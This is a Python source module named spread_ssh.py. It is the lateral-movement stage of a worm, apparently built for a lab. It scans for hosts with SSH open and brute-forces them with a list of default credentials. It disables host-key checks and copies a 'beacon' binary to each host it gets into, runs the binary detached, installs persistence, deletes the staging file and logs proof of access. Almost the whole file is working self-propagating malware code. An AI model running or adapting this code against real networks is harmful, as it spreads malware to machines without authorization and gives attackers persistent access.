# modules/spread_ssh.py — phase 2, shell out to sshpass under a pty via script(1)
import subprocess
import shutil

import config

if not shutil.which("sshpass"):
    raise RuntimeError("sshpass missing — sudo apt install sshpass")

_COMMON = [
    "-q",
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "LogLevel=ERROR",
    "-o", "HostKeyAlgorithms=+ssh-rsa",
    "-o", "PubkeyAcceptedAlgorithms=+ssh-rsa",
    "-o", "KexAlgorithms=+diffie-hellman-group14-sha1,diffie-hellman-group-exchange-sha1,diffie-hellman-group1-sha1",
    "-o", "MACs=+hmac-sha1",
    "-o", "Ciphers=+aes128-cbc,3des-cbc",
    "-o", "ConnectTimeout=5",
]

_SSH_OPTS = _COMMON + ["-o", "BatchMode=no"]
_SCP_OPTS = ["-O"] + _COMMON
_PROMPT = "'s password"

LAB_CREDS = [
    ("kali", "kali"),
    ("msfadmin", "msfadmin"),
    ("user", "user"),
    ("root", "toor"),
]

_spread_seen = set()


def _q(a):
    """Hand-quote an argv element for /bin/sh -c."""
    if a == "":
        return "''"
    if " " in a or "'" in a or '"' in a or "$" in a or "`" in a or "\\" in a:
        return '"' + a.replace("\\", "\\\\").replace('"', '\\"').replace("$", "\\$").replace("`", "\\`") + '"'
    return a


def _run(cmd, timeout=25):
    quoted = " ".join(_q(a) for a in cmd)
    wrapped = ["script", "-qec", quoted, "/dev/null"]
    try:
        return subprocess.run(wrapped, capture_output=True, text=True,
                              timeout=timeout)
    except subprocess.TimeoutExpired as e:
        return subprocess.CompletedProcess(cmd, 124, "", f"timeout: {e}")
    except FileNotFoundError as e:
        return subprocess.CompletedProcess(cmd, 127, "", f"missing binary: {e}")


def _ssh(ip, user, pw, command, timeout=25):
    cmd = ["sshpass", "-P", _PROMPT, "-p", pw, "ssh"] + _SSH_OPTS + [f"{user}@{ip}", command]
    return _run(cmd, timeout=timeout)


def _scp(ip, user, pw, local, remote):
    cmd = ["sshpass", "-P", _PROMPT, "-p", pw, "scp"] + _SCP_OPTS + [local, f"{user}@{ip}:{remote}"]
    return _run(cmd)


def _try_creds(ip):
    for user, pw in LAB_CREDS:
        r = _ssh(ip, user, pw, "echo ok", timeout=25)
        if r.returncode == 0 and "ok" in r.stdout:
            return (user, pw)
        print(f"[spread] {ip} {user} rc={r.returncode} err={r.stderr.strip()[:120]}")
    return None


def run(bin_path):
    from modules import discover, persist
    targets = [h["ip"] for h in discover.hosts() if h.get("ssh_open")]
    print(f"[spread] targets={len(targets)}")

    ok = 0
    for ip in targets:
        if ip in _spread_seen:
            continue
        _spread_seen.add(ip)

        creds = _try_creds(ip)
        if not creds:
            print(f"[spread] {ip} no cred worked")
            continue
        user, pw = creds
        print(f"[spread] {ip} auth ok (user={user})")

        # 1. upload beacon
        r = _scp(ip, user, pw, bin_path, config.WORM_PATH)
        if r.returncode != 0:
            print(f"[spread] {ip} upload fail rc={r.returncode}: {r.stderr.strip()[:160]}")
            continue

        # 2. exec beacon, detached
        cmd = (
            f"chmod +x {config.WORM_PATH} && "
            f"(setsid {config.WORM_PATH} </dev/null >/dev/null 2>&1 &) ; "
            f"sleep 1"
        )
        r = _ssh(ip, user, pw, cmd, timeout=25)
        if r.returncode != 0:
            print(f"[spread] {ip} exec fail rc={r.returncode}: {r.stderr.strip()[:160]}")
            continue

        # 3. install persistence
        def _ssh_call(c, timeout=25):
            return _ssh(ip, user, pw, c, timeout=timeout)

        if persist.install(ip, user, pw, _ssh_call):
            print(f"[spread] {ip} persistence installed")
        else:
            print(f"[spread] {ip} persistence incomplete")

        # 4. cleanup /tmp/.w (persist copied it to ~/.local/bin/.b)
        _ssh(ip, user, pw, f"rm -f {config.WORM_PATH}", timeout=10)

        # 5. proof
        r = _ssh(ip, user, pw, "hostname; id -un", timeout=10)
        print(f"[spread] {ip} exec ok — {r.stdout.strip()}")
        ok += 1

    print(f"[spread] spread ok={ok}/{len(targets)}")
    return ok